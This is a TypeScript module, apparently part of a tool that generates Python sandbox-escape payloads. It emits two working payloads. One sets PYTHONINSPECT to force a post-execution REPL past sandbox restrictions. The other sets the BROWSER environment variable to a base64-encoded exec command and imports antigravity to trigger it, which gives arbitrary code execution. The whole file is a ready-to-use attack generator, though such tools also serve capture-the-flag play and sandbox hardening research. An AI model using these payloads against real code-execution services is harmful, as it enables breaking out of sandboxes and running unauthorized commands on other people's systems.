import type { LimitationState } from '../../../types';
import type { ChainResult } from '../types';
import type { SolverStrategy } from './types';
import { chainToResult } from './types';
import { utf8ToBase64 } from '../../../utils/base64';

/**
 * Environment manipulation strategy — uses Python's os.environ to set
 * environment variables that alter Python's runtime behavior, enabling
 * code execution or file disclosure.
 *
 * Payloads produced:
 * - PYTHONINSPECT=1 — forces Python interactive mode after script execution
 * - BROWSER=command + antigravity — hijacks the webbrowser module to run
 *   a shell command when antigravity is imported
 */
export class EnvManipStrategy implements SolverStrategy {
  name = 'EnvManip';
  description = 'Python environment manipulation for code execution via PYTHONINSPECT and BROWSER/antigravity';

  solve(code: string, _limitations: LimitationState): ChainResult[] {
    const results: ChainResult[] = [];

    // PYTHONINSPECT: forces Python into interactive mode after execution,
    // giving the user a REPL regardless of sandbox restrictions
    results.push(chainToResult({
      payload: "__import__('os').environ.__setitem__('PYTHONINSPECT', '1')",
      technique: 'Env Manip: PYTHONINSPECT=1 (post-exec REPL)',
    }));

    // BROWSER + antigravity: set the BROWSER env var to execute Python code,
    // then import antigravity which triggers webbrowser.open(),
    // executing our Python code via the shell
    const escapedB64 = utf8ToBase64(code);
    results.push(chainToResult({
      payload: `__import__('os').environ.__setitem__('BROWSER', 'python -c "import base64;exec(base64.b64decode(\\'${escapedB64}\\').decode())" #%s');__import__('antigravity')`,
      technique: 'Env Manip: BROWSER + antigravity RCE',
    }));

    return results;
  }
}
